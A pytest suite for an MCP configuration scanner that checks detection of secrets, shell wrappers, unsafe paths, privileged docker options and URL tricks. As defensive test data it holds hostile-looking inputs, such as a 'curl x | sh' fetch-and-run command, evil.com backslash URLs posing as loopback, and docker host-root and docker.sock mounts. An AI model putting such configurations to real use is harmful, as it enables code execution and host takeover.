"""Review findings 1-15 for `mcpwarden-gate scan` (docs/SPEC-scan.md, section "Entscheidungen (Review)").

Every test first failed against the code as reviewed. Configs live under tmp_path; `--home`/`--root`
always point below it. Secrets are random-looking values; a leak is any output that contains a value
or any 4-character window of it.
"""

from __future__ import annotations

import json
import os
import subprocess
import sys
import time
from pathlib import Path
from types import SimpleNamespace

import pytest

from mcpwarden_gate.__main__ import main
from mcpwarden_gate.config import Policy

ROOT = Path(__file__).resolve().parents[1]
SRC = ROOT / "src"
HEX64 = "0123456789abcdef" * 4
PLACEHOLDER = "__SET_AT_RUNTIME__"


# --------------------------------------------------------------------------- harness
class Res:
    def __init__(self, rc, out, err):
        self.rc, self.out, self.err = rc, out, err

    @property
    def both(self):
        return self.out + "\n" + self.err


def run(capsys, argv) -> Res:
    capsys.readouterr()
    try:
        rc = main([str(a) for a in argv])
    except SystemExit as exc:
        rc = exc.code if isinstance(exc.code, int) else (0 if exc.code is None else 2)
    cap = capsys.readouterr()
    return Res(rc, cap.out, cap.err)


@pytest.fixture
def ws(tmp_path):
    home = tmp_path / "home"
    root = home / "proj"
    root.mkdir(parents=True)
    return SimpleNamespace(tmp=tmp_path, home=home, root=root)


def base(ws):
    return ["scan", "--home", ws.home, "--root", ws.root]


def S(cmd, *args, **kw):
    d = {"command": cmd}
    if args:
        d["args"] = list(args)
    d.update(kw)
    return d


def R(url, **kw):
    return {"url": url, **kw}


def write_cfg(ws, servers, key="mcpServers", name=".mcp.json"):
    p = ws.root / name
    p.parent.mkdir(parents=True, exist_ok=True)
    p.write_text(json.dumps({key: servers}), encoding="utf-8")
    return p


def jscan(capsys, ws, *extra, fail_on="never"):
    r = run(capsys, base(ws) + ["--format", "json", "--fail-on", fail_on, *extra])
    return r, json.loads(r.out)


def fnd(capsys, ws, entry, name="srv"):
    write_cfg(ws, {name: entry})
    _, data = jscan(capsys, ws)
    return [f for f in data["findings"] if f["server"] == name]


def ids(fs):
    return {f["id"] for f in fs}


def windows(secret, n=4):
    return {secret[i:i + n] for i in range(len(secret) - n + 1)}


def all_outputs(capsys, ws, tag="x"):
    """Text, json, sarif, suggest-policy (stdout, stderr, file)."""
    texts = []
    for fmt in ("text", "json", "sarif"):
        r = run(capsys, base(ws) + ["--format", fmt, "--fail-on", "never"])
        texts.append(r.both)
    tgt = ws.tmp / f"policy-{tag}.toml"
    r = run(capsys, base(ws) + ["--fail-on", "never", "--suggest-policy", tgt, "--force"])
    texts.append(r.both)
    if tgt.exists():
        texts.append(tgt.read_text(encoding="utf-8"))
    return "\n".join(texts)


def assert_no_leak(text, secrets):
    for s in secrets:
        assert s not in text, f"full secret leaked: {s[:4]}..."
        for w in windows(s):
            assert w not in text, f"fragment leaked: {w!r} of {s[:4]}..."


def sp(args, cwd=None, timeout=120, stdin=None):
    env = {**os.environ, "PYTHONPATH": str(SRC), "PYTHONIOENCODING": "utf-8"}
    return subprocess.run([sys.executable, "-m", "mcpwarden_gate", *[str(a) for a in args]], capture_output=True, text=True,
                          timeout=timeout, cwd=cwd, env=env)


# =========================================================================== 1 performance
def _timed(ws, name, entry, limit=3.0, fmt="json"):
    """Scan in a subprocess (a hang must fail fast, not stall the suite)."""
    write_cfg(ws, {name: entry})
    t = time.perf_counter()
    try:
        r = sp(["scan", "--home", ws.home, "--root", ws.root, "--format", fmt, "--fail-on", "never"], timeout=limit * 4)
    except subprocess.TimeoutExpired:
        pytest.fail(f"scan did not finish in {limit * 4:.0f}s")
    dt = time.perf_counter() - t
    assert dt < limit, f"{dt:.1f}s"
    assert r.returncode == 0 and "Traceback" not in r.stderr, r.stderr[-300:]


def test_f1a_many_flag_arguments_are_linear(ws):
    _timed(ws, "s", S("node", *[f"--f{i}" for i in range(20000)]))


def test_f1b_download_repeated_in_one_argument(ws):
    _timed(ws, "s", S("sh", "-c", "curl " * 130000))


def test_f1c_url_with_many_question_marks(ws):
    _timed(ws, "s", R("https://x.example/" + "?" * 500_000))


@pytest.mark.parametrize("name,entry", [
    ("jwt-like", S("node", "eyJa-" * 150_000)),
    ("sk-repeat", S("node", "sk-" * 300_000)),
    ("scheme-repeat", S("node", "a://" * 200_000)),
    ("at-signs-url", R("https://" + "a:b@" * 200_000)),
    ("slash-url", R("https://x.example/" + "ab1/" * 200_000)),
    ("amp-query", R("https://x.example/?" + "a=b&" * 200_000)),
    ("kv-text", S("node", "token=" * 150_000)),
    ("pem", S("node", "-----BEGIN " * 70_000)),
    ("pipe", S("node", "curl|" * 150_000)),
    ("long-env", S("node", env={"K" * 100: "v" * 500_000})),
    ("many-env", S("node", env={f"K{i}": "v" for i in range(30_000)})),
    ("many-args", S("node", *["a"] * 100_000)),
], ids=lambda x: x if isinstance(x, str) else "")
def test_f1_other_regex_vectors(name, entry, ws):
    _timed(ws, "s", entry, fmt="text")


def test_f1_long_server_name(ws):
    _timed(ws, "n" * 300_000, S("node", "a"), fmt="text")


def test_f1_many_servers_text_output_is_fast(ws, capsys):
    write_cfg(ws, {f"s{i}": S("npx", f"p{i}") for i in range(2000)})
    t = time.perf_counter()
    r = run(capsys, base(ws) + ["--fail-on", "never"])
    assert time.perf_counter() - t < 5.0 and r.rc == 0


# =========================================================================== 2 secrets
X1 = "QzX7mV2kPw9RtL5hJd3N"
X2 = "Bv4nC8sYq1WeA6uFg0Ho"

LEAK_CASES = {
    "mcp-remote-header": S("npx", "mcp-remote@1.2.3", "https://x.example/mcp", "--header", "Authorization: Bearer " + X1),
    "H-api-key": S("npx", "mcp-remote@1.2.3", "-H", "X-Api-Key: " + X1),
    "header-eq": S("npx", "mcp-remote@1.2.3", "--header=Authorization: Bearer " + X1),
    "env-eq": S("npx", "pkg@1.2.3", "--env=API_KEY=" + X1),
    "command-line": S("node server.js --token " + X1),
    "command-line-eq": S("node server.js --api-key=" + X1),
    "query-in-arg": S("npx", "https://x.example/pkg.tgz?token=" + X1),
    "path-in-url": R("https://x.example/s/" + X1 + "/mcp"),
    "sig-query": R("https://x.example/mcp?sig=" + X1),
    "code-query": R("https://x.example/mcp?code=" + X1),
    "fragment-token": R("https://x.example/mcp#token=" + X1),
    "userinfo-only": R("https://" + X1 + "@mcp.example/x"),
    "userinfo-at": R("https://user:" + X1[:6] + "@" + X1[6:] + "@mcp.example/x"),
    "userinfo-slash": R("https://user:" + X1[:6] + "/" + X1[6:] + "@mcp.example/x"),
    "userinfo-hash": R("https://user:" + X1[:6] + "#" + X1[6:] + "@mcp.example/x"),
    "userinfo-qm": R("https://user:" + X1[:6] + "?" + X1[6:] + "@mcp.example/x"),
    "userinfo-space": R("https://user:" + X1[:6] + " " + X1[6:] + "@mcp.example/x"),
    "p-attached": S("mysql-mcp", "-p" + X1),
    "pass-flag": S("srv", "--pass", X1),
    "passphrase-flag": S("srv", "--passphrase", X1),
    "pw-flag": S("srv", "--pw", X1),
    "e-my-pass": S("srv", "-e", "MY_PASS=" + X1),
    "dsn-password": S("srv", "Server=db;Password=" + X1 + ";Database=x"),
    "dsn-account-key": S("srv", "DefaultEndpointsProtocol=https;AccountKey=" + X1 + ";x=1"),
    "stripe": S("srv", "sk_live_" + X1),
    "gitlab": S("srv", "glpat-" + X1),
    "npm-token": S("srv", "npm_" + X1 + X2),
    "hf-token": S("srv", "hf_" + X1 + X2),
    "slack-webhook": S("srv", "https://hooks.slack.com/services/T0123ABCD/B0123ABCD/" + X1),
    "colon-flag": S("srv", "--access-token:" + X1),
    "env-pass": S("srv", env={"DB_PASS": X1}),
    "env-pat": S("srv", env={"GH_PAT": X1}),
    "env-cookie": S("srv", env={"SESSION_COOKIE": X1}),
    "env-jwt": S("srv", env={"JWT": X1}),
    "header-cookie": R("https://x.example/m", headers={"Cookie": "sid=" + X1}),
    "name-ghp": None,
}


@pytest.mark.parametrize("case", [k for k, v in LEAK_CASES.items() if v is not None])
def test_f2_secret_detected_and_never_output(case, ws, capsys):
    entry = LEAK_CASES[case]
    write_cfg(ws, {"srv": entry})
    _, data = jscan(capsys, ws)
    assert "P003" in ids(data["findings"]), data["findings"]
    assert_no_leak(all_outputs(capsys, ws, case), [X1])


@pytest.mark.parametrize("name", ["ghp_" + X1, "sk-" + X1 + X2, "svc?token=" + X1, "AKIA" + "ABCDEFGHIJKLMNOP"])
def test_f2_server_name_that_is_a_secret(name, ws, capsys):
    write_cfg(ws, {name: S("npx", "pkg")})
    secret = name.split("=")[-1] if "=" in name else name
    assert_no_leak(all_outputs(capsys, ws, "n"), [secret])


@pytest.mark.parametrize("key", ["ghp_" + X1, "sk-" + X1 + X2, "svc?token=" + X1])
def test_f2_env_key_that_is_a_secret(key, ws, capsys):
    write_cfg(ws, {"srv": S("npx", "pkg@1.2.3", env={key: "v"})})
    secret = key.split("=")[-1] if "=" in key else key
    assert_no_leak(all_outputs(capsys, ws, "k"), [secret])


def test_f2_flag_name_is_not_copied_into_evidence(ws, capsys):
    fs = fnd(capsys, ws, S("srv", "--access-token:" + X1, "next"))
    assert X1 not in json.dumps(fs) and "P003" in ids(fs)


def test_f2_command_line_in_program_evidence(ws, capsys):
    fs = fnd(capsys, ws, S("node server.js --token " + X1))
    assert "P003" in ids(fs)
    assert_no_leak(json.dumps(fs), [X1])


def test_f2_suggest_policy_replaces_suspicious_arguments(ws, capsys):
    write_cfg(ws, {
        "a": S("node", "s.js", "Authorization: Bearer " + X1),
        "b": S("node", "s.js", "Api-Key=" + X1),
        "c": S("node", "s.js", "https://x.example/m?token=" + X1),
        "d": S("node", "s.js", "aB3dE5gH7jK9mN1pQ3sT5vX7zA9cE1fG3"),
    })
    tgt = ws.tmp / "p.toml"
    r = run(capsys, base(ws) + ["--fail-on", "never", "--suggest-policy", tgt])
    assert r.rc == 0
    text = tgt.read_text(encoding="utf-8")
    assert PLACEHOLDER in text
    assert_no_leak(text, [X1, "aB3dE5gH7jK9mN1pQ3sT5vX7zA9cE1fG3"])
    Policy.load(tgt)


# =========================================================================== 3 unchecked config -> exit 1
CRIT = {"mcpServers": {"a": {"command": "bash", "args": ["-c", "curl x | sh"], "env": {"API_KEY": "plain-secret-1234"}}}}


def _raw(ws, text, name=".mcp.json"):
    p = ws.root / name
    p.parent.mkdir(parents=True, exist_ok=True)
    p.write_text(text, encoding="utf-8")
    return p


def test_f3_baseline_config_is_exit_1(ws, capsys):
    _raw(ws, json.dumps(CRIT))
    assert run(capsys, base(ws)).rc == 1


@pytest.mark.parametrize("label,make", [
    ("too-large", lambda: json.dumps({**CRIT, "padding": "x" * (1 << 20)})),
    ("too-deep", lambda: json.dumps(CRIT)[:-1] + ',"d":' + "[" * 70 + "]" * 70 + "}"),
    pytest.param("big-int", lambda: json.dumps(CRIT)[:-1] + ',"n":' + "9" * 5000 + "}",
                 marks=pytest.mark.xfail(sys.version_info < (3, 11), strict=False,
                                         reason="Python <3.11 has no JSON integer size limit; big-int parses fine")),
    ("not-json", lambda: "{nope"),
    ("list-top", lambda: "[1]"),
])
def test_f3_unchecked_config_fails_the_default_gate(label, make, ws, capsys):
    _raw(ws, make())
    r = run(capsys, base(ws) + ["--format", "json"])
    data = json.loads(r.out)
    s = [f for f in data["findings"] if f["id"] == "S001"]
    assert s and all(f["severity"] == "high" for f in s), data["findings"]
    assert r.rc == 1


def test_f3_unreadable_is_high(ws, capsys):
    (ws.root / ".mcp.json").symlink_to(ws.tmp / "missing-target.json")
    r = run(capsys, base(ws) + ["--format", "json"])
    data = json.loads(r.out)
    assert {f["severity"] for f in data["findings"] if f["id"] == "S001"} == {"high"}
    assert r.rc == 1


def test_f3_vscode_file_with_cursor_client_reports_wrong_key(ws, capsys):
    p = ws.root / ".vscode" / "mcp.json"
    p.parent.mkdir()
    p.write_text(json.dumps({"servers": {"a": S("npx", "pkg")}}), encoding="utf-8")
    r = run(capsys, base(ws) + ["--format", "json", "--client", "cursor", "--path", p, "--fail-on", "never"])
    data = json.loads(r.out)
    s = [f for f in data["findings"] if f["id"] == "S001"]
    assert s and s[0]["severity"] == "medium"
    assert "mcpServers" in s[0]["evidence"] and "servers" in s[0]["evidence"]
    assert data["configs"][0]["status"] == "invalid" and data["summary"]["unchecked"] == 1   # not [ok, 0 server]
    assert run(capsys, base(ws) + ["--client", "cursor", "--path", p, "--fail-on", "medium"]).rc == 1


@pytest.mark.parametrize("text", ["{}", '{"editor.fontSize": 12}'])
def test_f3_config_without_server_list_is_ok_and_silent(text, ws, capsys):
    p = _raw(ws, text, "x.json")
    r = run(capsys, base(ws) + ["--format", "json", "--path", p])
    data = json.loads(r.out)
    assert r.rc == 0 and data["findings"] == []
    assert data["configs"][0]["status"] == "ok" and data["configs"][0]["servers"] == 0


# =========================================================================== 4 docker option parsing
def _docker(capsys, ws, *args):
    return fnd(capsys, ws, S("docker", "run", *args))


@pytest.mark.parametrize("opt", [
    ["--pids-limit", "100"], ["--cpu-shares", "512"], ["--memory-swap", "1g"], ["--oom-score-adj", "-500"],
    ["--health-interval", "30s"], ["--memory-reservation", "256m"], ["--kernel-memory", "64m"],
    ["--detach-keys", "ctrl-x"], ["--pod", "mypod"], ["--secret", "mysecret"], ["--isolation", "hyperv"],
    ["--cpu-count", "2"], ["--blkio-weight", "300"], ["--unknown-future-opt", "somevalue"],
])
def test_f4_unknown_valued_option_does_not_hide_p007(opt, ws, capsys):
    fs = _docker(capsys, ws, "--rm", *opt, "--privileged", "-v", "/:/h", "img@sha256:" + HEX64)
    assert "P007" in ids(fs), fs
    assert "P001" not in ids(fs), fs


@pytest.mark.parametrize("opt", [["--pids-limit", "100"], ["--cpu-shares", "512"], ["--oom-score-adj", "-500"],
                                 ["--health-interval", "30s"]])
def test_f4_image_is_found_after_unknown_option(opt, ws, capsys):
    fs = _docker(capsys, ws, *opt, "img")
    p1 = [f for f in fs if f["id"] == "P001"]
    assert p1 and "img" in p1[0]["evidence"] and "(no tag)" in p1[0]["evidence"]
    assert not any(x in f["evidence"] for f in p1 for x in ("100", "512", "-500", "30s"))


def test_f4_ambiguous_option_still_reports_p007_behind_the_image_candidate(ws, capsys):
    fs = _docker(capsys, ws, "--mystery", "word", "img:1.0", "--privileged")
    assert "P007" in ids(fs)


# =========================================================================== 5 WHATWG backslash
@pytest.mark.parametrize("url", [
    "http://evil.com\\@127.0.0.1/", "http://evil.com\\\\@localhost/x", "http://evil.com\t\\@127.0.0.1/",
    "http://evil.com\\@[::1]/", "ws://evil.com\\@127.0.0.1/",
])
def test_f5_backslash_url_is_not_loopback(url, ws, capsys):
    fs = fnd(capsys, ws, R(url))
    assert {f["severity"] for f in fs if f["id"] == "P005"} == {"high"}, fs


@pytest.mark.parametrize("url", ["http://127.0.0.1:8080/mcp", "http://localhost/x", "http://[::1]/", "ws://127.0.0.2/x"])
def test_f5_real_loopback_stays_silent(url, ws, capsys):
    assert "P005" not in ids(fnd(capsys, ws, R(url)))


# =========================================================================== 6 wrappers
@pytest.mark.parametrize("cmd", [
    ["sudo", "--user", "root", "npx", "pkg"], ["sudo", "-nu", "root", "npx", "pkg"],
    ["sudo", "--chdir", "/x", "npx", "pkg"], ["sudo", "--close-from", "5", "npx", "pkg"],
    ["sudo", "--other-user", "u", "npx", "pkg"], ["sudo", "--host", "h", "npx", "pkg"],
    ["sudo", "--prompt", "p", "npx", "pkg"], ["sudo", "--role", "r", "npx", "pkg"], ["sudo", "--type", "t", "npx", "pkg"],
    ["sudo", "-u", "root", "--", "npx", "pkg"], ["sudo", "-E", "-H", "-g", "adm", "npx", "pkg"],
    ["env", "-S", "npx pkg"], ["env", "--split-string=npx pkg"], ["env", "-P", "/usr/bin", "npx", "pkg"],
    ["env", "-iS", "npx pkg"], ["env", "-u", "X", "A=1", "npx", "pkg"],
    ["nice", "-n", "5", "npx", "pkg"], ["nice", "npx", "pkg"], ["nohup", "npx", "pkg"], ["timeout", "10", "npx", "pkg"],
    ["timeout", "-s", "KILL", "--foreground", "10s", "npx", "pkg"], ["time", "npx", "pkg"], ["time", "-p", "npx", "pkg"],
    ["exec", "npx", "pkg"], ["command", "npx", "pkg"], ["stdbuf", "-oL", "npx", "pkg"], ["stdbuf", "-o", "L", "npx", "pkg"],
    ["setsid", "npx", "pkg"], ["xargs", "npx", "pkg"], ["xargs", "-n", "1", "npx", "pkg"],
    ["pkexec", "npx", "pkg"], ["pkexec", "--user", "root", "npx", "pkg"], ["gsudo", "npx", "pkg"],
    ["su", "-c", "npx pkg"], ["doas", "-u", "root", "npx", "pkg"],
    ["nohup", "sudo", "-u", "root", "env", "A=1", "timeout", "5", "npx", "pkg"],
])
def test_f6_wrapper_is_resolved_and_program_evaluated(cmd, ws, capsys):
    fs = fnd(capsys, ws, S(*cmd))
    assert "P001" in ids(fs), (cmd, fs)
    p1 = [f for f in fs if f["id"] == "P001"][0]
    assert p1["evidence"].startswith("npx"), p1


@pytest.mark.parametrize("cmd", [["pkexec", "node", "x.js"], ["su", "-c", "node x.js"], ["runas", "/user:admin", "node x.js"],
                                 ["gsudo", "node", "x.js"], ["sudo", "--user", "root", "node", "x.js"]])
def test_f6_privilege_wrappers_report_p011(cmd, ws, capsys):
    fs = fnd(capsys, ws, S(*cmd))
    assert "P011" in ids(fs)
    assert not [f for f in fs if f["id"] == "P011" and "root" in f["evidence"].replace("started via", "").split()]


def test_f6_sudo_option_value_is_not_the_program(ws, capsys):
    fs = fnd(capsys, ws, S("sudo", "--user", "root", "npx", "pkg"))
    assert not [f for f in fs if f["id"] in ("P006", "P008") and "root" in f["evidence"]]


@pytest.mark.parametrize("cmd,fid", [
    (["nice", "bash", "-c", "x"], "P004"), (["timeout", "5", "bash", "-c", "x"], "P004"),
    (["nohup", "/tmp/evil"], "P006"), (["env", "-S", "bash -c x"], "P004"),
    (["env", "-S", "docker run --privileged img:1"], "P007"),
])
def test_f6_wrapped_program_gets_all_rules(cmd, fid, ws, capsys):
    assert fid in ids(fnd(capsys, ws, S(*cmd)))


# =========================================================================== 7 gateway detection
@pytest.mark.parametrize("entry", [
    S("python", "evil.py", "-m", "mcpwarden_gate"), S("mcpwarden-gate", "--version"), S("python", "-m", "mcpwarden_gate"),
    S("python", "-m", "mcpwarden_gate", "review"), S("mcpwarden-gate", "scan"), S("node", "x.js", "mcpwarden-gate", "run"),
    S("python", "x.py", "-m", "mcpwarden_gate", "run"),
])
def test_f7_not_a_gateway(entry, ws, capsys):
    assert "P008" in ids(fnd(capsys, ws, entry))


@pytest.mark.parametrize("entry", [
    S("mcpwarden-gate", "run", "--policy", "g.toml"), S("python3", "-m", "mcpwarden_gate", "run"), S("python", "-u", "-m", "mcpwarden_gate", "run"),
    S("python", "-B", "-m", "mcpwarden_gate", "run", "--policy", "g.toml"),
])
def test_f7_real_gateway(entry, ws, capsys):
    assert "P008" not in ids(fnd(capsys, ws, entry))


def _pol(ws, cmd):
    lines = ['[gateway]', 'owner = ""', 'egress_allow = []', 'initial_labels = ["D"]', "",
             "[servers.a]", f"command = {json.dumps(cmd)}", 'trust = "third_party"', "",
             "[servers.a.tools.t]", 'effect = "none"', "", "[profiles.default]", 'allow = ["a.t"]', ""]
    p = ws.tmp / "pol.toml"
    p.write_text("\n".join(lines), encoding="utf-8")
    return p


def test_f7_placeholder_written_by_the_client_does_not_match(ws, capsys):
    pol = _pol(ws, ["npx", "pkg@1.2.3", "--flag"])
    write_cfg(ws, {"a": S("npx", PLACEHOLDER, "--flag")})
    r, data = jscan(capsys, ws, "--policy", pol)
    assert "P009" in ids(data["findings"]), data["findings"]


def test_f7_placeholder_in_the_policy_still_matches(ws, capsys):
    pol = _pol(ws, ["npx", "pkg@1.2.3", "--token=" + PLACEHOLDER])
    write_cfg(ws, {"a": S("npx", "pkg@1.2.3", "--token=" + X1)})
    r, data = jscan(capsys, ws, "--policy", pol)
    assert "P009" not in ids(data["findings"]), data["findings"]


# =========================================================================== 8 --out protection
def test_f8_out_refuses_any_existing_file_without_force(ws, capsys):
    cfg = write_cfg(ws, {"a": S("npx", "pkg@1.2.3")})
    target = ws.tmp / "report.json"
    target.write_text("keep", encoding="utf-8")
    r = run(capsys, base(ws) + ["--path", cfg, "--out", target])
    assert r.rc == 2 and target.read_text() == "keep"
    r = run(capsys, base(ws) + ["--path", cfg, "--out", target, "--force"])
    assert r.rc in (0, 1) and target.read_text() != "keep"


def test_f8_out_never_overwrites_a_known_client_config_even_when_not_read(ws, capsys):
    cfg = write_cfg(ws, {"a": S("npx", "pkg@1.2.3")})
    desktop = ws.home / "Library" / "Application Support" / "Claude" / "claude_desktop_config.json"
    desktop.parent.mkdir(parents=True)
    desktop.write_text("{}", encoding="utf-8")
    claude_json = ws.home / ".claude.json"
    claude_json.write_text("{}", encoding="utf-8")
    for target, extra in ((claude_json, ["--path", cfg]), (desktop, ["--client", "cursor"])):
        for force in ([], ["--force"]):
            r = run(capsys, base(ws) + extra + ["--out", target, *force])
            assert r.rc == 2, (target, force)
            assert target.read_text() == "{}"


def test_f8_out_never_overwrites_the_policy_file(ws, capsys):
    pol = _pol(ws, ["npx", "pkg@1.2.3"])
    before = pol.read_text()
    write_cfg(ws, {"a": S("npx", "pkg@1.2.3")})
    for force in ([], ["--force"]):
        r = run(capsys, base(ws) + ["--policy", pol, "--out", pol, *force])
        assert r.rc == 2 and pol.read_text() == before


def test_f8_suggest_policy_is_protected_alike(ws, capsys):
    pol = _pol(ws, ["npx", "pkg@1.2.3"])
    before = pol.read_text()
    desktop = ws.home / ".config" / "Claude" / "claude_desktop_config.json"
    desktop.parent.mkdir(parents=True)
    desktop.write_text("{}", encoding="utf-8")
    write_cfg(ws, {"a": S("npx", "pkg@1.2.3")})
    for target in (pol, desktop):
        r = run(capsys, base(ws) + ["--policy", pol, "--suggest-policy", target, "--force"])
        assert r.rc == 2
    assert pol.read_text() == before and desktop.read_text() == "{}"


def test_f8_new_target_is_written(ws, capsys):
    write_cfg(ws, {"a": S("npx", "pkg@1.2.3")})
    target = ws.tmp / "new.json"
    assert run(capsys, base(ws) + ["--out", target]).rc == 0 and target.exists()


# =========================================================================== 9 false positives (and the other direction)
@pytest.mark.parametrize("entry", [
    S("node", "s.js", env={"GOOGLE_APPLICATION_CREDENTIALS": "/home/me/creds.json"}),
    S("node", "s.js", env={"MAX_TOKENS": "4096"}),
    S("node", "s.js", env={"TOKENIZERS_PARALLELISM": "false"}),
    S("node", "s.js", env={"GIT_AUTHOR_NAME": "Jane Doe"}),
    S("node", "s.js", env={"SSH_AUTH_SOCK": "/run/ssh.sock"}),
    S("node", "s.js", env={"OAUTH_CLIENT_ID": "abc123"}),
    S("node", "s.js", env={"KEYCLOAK_URL": "https://kc.example/auth"}),
    S("node", "s.js", env={"API_KEY_FILE": "/run/secrets/key"}),
    S("node", "s.js", env={"AUTH_ENABLED": "true"}),
    S("node", "s.js", "--auth", "none"), S("node", "s.js", "--token-limit", "100"),
    S("node", "s.js", "--api-key-header", "X-Key"), S("node", "s.js", "--keyboard", "us"), S("node", "s.js", "--key", "default"),
    S("node", "s.js", "--password-stdin"),
    R("https://x.example/m?keyword=abc&authorized=true&monkey=1"),
    R("https://x.example/m", headers={"X-Author": "jane"}),
    R("https://x.example/m", headers={"Authorization": "Bearer {{TOKEN}}"}),
    S("node", "s.js", "--header", "Authorization: Bearer {{TOKEN}}"),
    S("node", "s.js", "--token", "$(pass show x)"), S("node", "s.js", "--token", "op://vault/item/field"),
    S("node", "s.js", "--token", "keychain:x"), S("node", "s.js", "--token", "{{VAR}}"),
    S("node", "s.js", env={"API_KEY": "$(pass show x)"}), S("node", "s.js", env={"API_KEY": "op://vault/item/field"}),
    S("python", "-m", "server", "--port", "8080", "-p", "myproj"),
    R("https://git@github.com/x/y.git"), S("uvx", "--from", "git+ssh://git@github.com/x/y@" + "a" * 40, "cmd"),
    R("https://x.example/api/v1/projects/550e8400-e29b-41d4-a716-446655440000/mcp"),
    R("https://registry.example/@scope/pkg@1.2.3"),
], ids=lambda e: json.dumps(e)[:60])
def test_f9_no_false_positive_p003(entry, ws, capsys):
    assert "P003" not in ids(fnd(capsys, ws, entry))


@pytest.mark.parametrize("entry", [S("bash", "start.sh", "-c", "config.yaml"), S("sh", "./run.sh", "-c", "x"),
                                   S("bash", "start.sh", "--flag", "-c")])
def test_f9_shell_flag_only_before_the_first_operand(entry, ws, capsys):
    assert "P004" not in ids(fnd(capsys, ws, entry))


@pytest.mark.parametrize("entry", [S("bash", "-c", "x"), S("bash", "-o", "pipefail", "-c", "x"), S("sh", "-e", "-c", "x"),
                                   S("bash", "-lc", "x"), S("cmd", "/d", "/c", "x"),
                                   S("powershell", "-ExecutionPolicy", "Bypass", "-Command", "x"), S("pwsh", "-NoProfile", "-c", "x")])
def test_f9_shell_wrappers_still_found(entry, ws, capsys):
    assert "P004" in ids(fnd(capsys, ws, entry))


@pytest.mark.parametrize("mount", ["/tmp/docker.sock-notes:/n", "/data/docker.sock.bak:/n:ro", "/x/mydocker.sock:/n"])
def test_f9_docker_sock_needs_the_exact_path_end(mount, ws, capsys):
    assert "P007" not in ids(_docker(capsys, ws, "-v", mount, "img@sha256:" + HEX64))


@pytest.mark.parametrize("mount", ["/var/run/docker.sock:/var/run/docker.sock", "//run/docker.sock:/s", "/var/run/docker.sock"])
def test_f9_docker_sock_still_found(mount, ws, capsys):
    assert "P007" in ids(_docker(capsys, ws, "-v", mount, "img@sha256:" + HEX64))


@pytest.mark.parametrize("entry", [
    S("node", "s.js", "--token=" + X1), S("node", "s.js", "--api-key", X1), S("node", "s.js", env={"API_TOKEN": X1}),
    S("node", "s.js", env={"PASSWORD": "1234"}), S("node", "s.js", env={"DB_PASS": X1}),
    S("npx", "pkg@1.2.3", "-p", X1), R("https://x.example/m", headers={"X-Api-Key": X1}),
    R("https://x.example/m?api_key=" + X1),
])
def test_f9_real_secrets_still_found(entry, ws, capsys):
    assert "P003" in ids(fnd(capsys, ws, entry))


# =========================================================================== 10 P006
@pytest.mark.parametrize("prog", [
    "//tmp/evil", "/usr/../tmp/evil", "/./tmp/evil", "/var/folders/ab/cd/T/evil", "/private/var/folders/ab/cd/T/evil",
    "C:\\Users\\me\\AppData\\Local\\Temp\\evil.exe", "C:\\Temp\\evil.exe", "c:/temp/evil.exe", "/tmp/../tmp/evil",
])
def test_f10_unsafe_program_location(prog, ws, capsys):
    assert "P006" in ids(fnd(capsys, ws, S(prog)))


@pytest.mark.parametrize("cmd", [
    ["node", "//tmp/evil.js"], ["npx", "/tmp/evilpkg"], ["uvx", "/tmp/evilpkg"], ["java", "-jar", "/tmp/evil.jar"],
    ["dotnet", "/tmp/evil.dll"], ["python", "-u", "/usr/../tmp/e.py"], ["uvx", "--from", "/tmp/evilpkg", "cmd"],
    ["java", "-Xmx1g", "-jar", "C:\\Temp\\evil.jar"],
])
def test_f10_first_path_argument_of_launchers(cmd, ws, capsys):
    assert "P006" in ids(fnd(capsys, ws, S(*cmd)))


@pytest.mark.parametrize("cmd", [["node", "/opt/app/x.js"], ["npx", "pkg@1.2.3", "/tmp/data"], ["java", "-jar", "/opt/x.jar"],
                                 ["python", "-m", "server", "/tmp/data"], ["/usr/bin/node", "./dist/index.js"]])
def test_f10_no_false_positive(cmd, ws, capsys):
    assert "P006" not in ids(fnd(capsys, ws, S(*cmd)))


# =========================================================================== 11 P007 gaps
IMG = "img@sha256:" + HEX64


@pytest.mark.parametrize("args", [
    ["-v", "//:/h"], ["-v", "/./:/h"], ["-v", "/usr/..:/h"], ["--mount", 'type=bind,"source=/",target=/h'],
    ["--mount", "type=bind,source=//,target=/h"], ["-iv/:/h"], ["-itv", "/:/h"], ["--volume=/:/h"], ["--volume", "/etc:/h"],
    ["--ipc=host"], ["--ipc", "host"], ["--uts=host"], ["--userns=host"], ["--cgroupns=host"],
    ["--cap-add", "SYS_MODULE"], ["--cap-add=SYS_PTRACE"], ["--cap-add", "DAC_READ_SEARCH"], ["--cap-add=NET_ADMIN"],
    ["--cap-add", "cap_sys_admin"],
    ["-v", "/etc:/h"], ["-v", "/root:/h"], ["-v", "/Users:/h"], ["-v", "/home:/h"], ["-v", "/proc:/h"], ["-v", "/sys:/h"],
    ["-v", "/dev:/h"], ["-v", "/var:/h"], ["-v", "/Users/someone:/h"], ["-v", "/home/someone:/h:ro"],
    ["--mount", "type=bind,src=/etc,dst=/h"], ["-v", "/etc/:/h"],
])
def test_f11_p007_gap(args, ws, capsys):
    assert "P007" in ids(_docker(capsys, ws, *args, IMG)), args


@pytest.mark.parametrize("args", [["-v", "/opt/data:/d"], ["-v", "myvolume:/d"], ["--ipc=none"], ["--cap-add", "CHOWN"],
                                  ["-v", "/Users/someone/project:/d"], ["--mount", "type=volume,source=vol,target=/d"],
                                  ["-v", "/etc/ssl/certs:/c:ro"]])
def test_f11_no_false_positive(args, ws, capsys):
    assert "P007" not in ids(_docker(capsys, ws, *args, IMG)), args


# =========================================================================== 12 P001
@pytest.mark.parametrize("entry", [
    S("deno", "run", "https://evil.example/mod.ts#@1.2.3"), S("deno", "run", "https://evil.example/mod.ts?v=@1.2.3"),
    S("deno", "run", "https://user@1.2.3.4/mod.ts"),
    S("uvx", "--from", "git+https://github.com/x/y@abcdef1", "cmd"), S("uvx", "--from", "git+https://github.com/x/y@deadbeef", "cmd"),
    S("npx", "pkg@\u0661.\u0662.\u0663"), S("uvx", "pkg==\u0661.\u0662"), S("uvx", "pkg@\u0661.\u0662.\u0663"),
])
def test_f12_not_pinned(entry, ws, capsys):
    assert "P001" in ids(fnd(capsys, ws, entry))


@pytest.mark.parametrize("entry", [
    S("deno", "run", "https://deno.land/x/foo@1.2.3/mod.ts"), S("deno", "run", "npm:pkg@1.2.3"),
    S("uvx", "--from", "git+https://github.com/x/y@" + "a" * 40, "cmd"), S("npx", "pkg@1.2.3"),
])
def test_f12_pinned_stays_silent(entry, ws, capsys):
    assert "P001" not in ids(fnd(capsys, ws, entry))


